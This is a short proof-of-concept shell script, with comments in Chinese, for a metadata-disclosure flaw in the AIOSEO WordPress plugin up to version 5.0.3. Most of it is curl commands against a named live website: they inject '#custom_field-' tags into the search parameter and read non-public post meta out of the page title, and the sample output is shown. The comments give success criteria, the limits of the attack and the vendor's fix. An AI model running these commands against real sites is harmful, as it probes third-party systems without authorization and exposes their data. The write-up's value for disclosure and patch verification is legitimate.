# AIOSEO <=5.0.3 非预期 post meta 读取（CVE-2026-109367 型）
# 前置：WordPress + AIOSEO <=5.0.3；匿名可访问搜索页；至少一篇已发布文章可被命中
# 关键：s = "<命中词> -#custom_field-<meta_key>"
#   '-' 让 tag 段只生成 NOT LIKE（不破坏结果集），命中词仍能搜出文章
#   首条结果被设为 global $post，get_post_meta 读出的值拼进 <title>

B="https://blog-jp.btcc.com"

# 0) 确认版本
curl -sS -k "$B/wp-content/plugins/all-in-one-seo-pack/readme.txt" | grep -m1 "Stable tag"

# 1) 基线（有结果）
curl -sS -k "$B/?s=BTCC" | grep -o "<title>[^<]*</title>"
# -> <title>BTCC - BTCC wiki</title>

# 2) 阴性对照：不存在的 meta 键（tag 被消费但为空）
curl -sS -k "$B/?s=BTCC%20-%23custom_field-zzq_nonexist_control" | grep -o "<title>[^<]*</title>"
# -> <title>BTCC - - BTCC wiki</title>

# 3) PoC：读取首条结果的非公开 meta
curl -sS -k "$B/?s=BTCC%20-%23custom_field-_edit_lock" | grep -o "<title>[^<]*</title>"
# -> <title>BTCC -1780041247:2 - BTCC wiki</title>

# 4) 其他字段 / 定向其他文章
curl -sS -k "$B/?s=BTCC%20-%23custom_field-_thumbnail_id"   # -> <title>BTCC -201681 - BTCC wiki</title>
curl -sS -k "$B/?s=BTCC%20-%23custom_field-_edit_last"      # -> <title>BTCC -2 - BTCC wiki</title>
curl -sS -k "$B/?s=%E3%83%AA%E3%83%BC%E3%83%89%E3%83%88%E3%83%AC%E3%83%BC%E3%83%80%E3%83%BC%20-%23custom_field-_edit_lock"

# 判据：tag 被消费且出现值 = 漏洞成立；tag 原样保留 = 不成立（版本已修复/模板未含 #search_term）
# 不可达：post_status=draft/private/future 被 WP 核心忽略，读不到草稿/私密；wp_options 不属 post meta
# 补丁：5.0.4 新增 escapeTags()（# -> &#35;）并用于 search_term 分支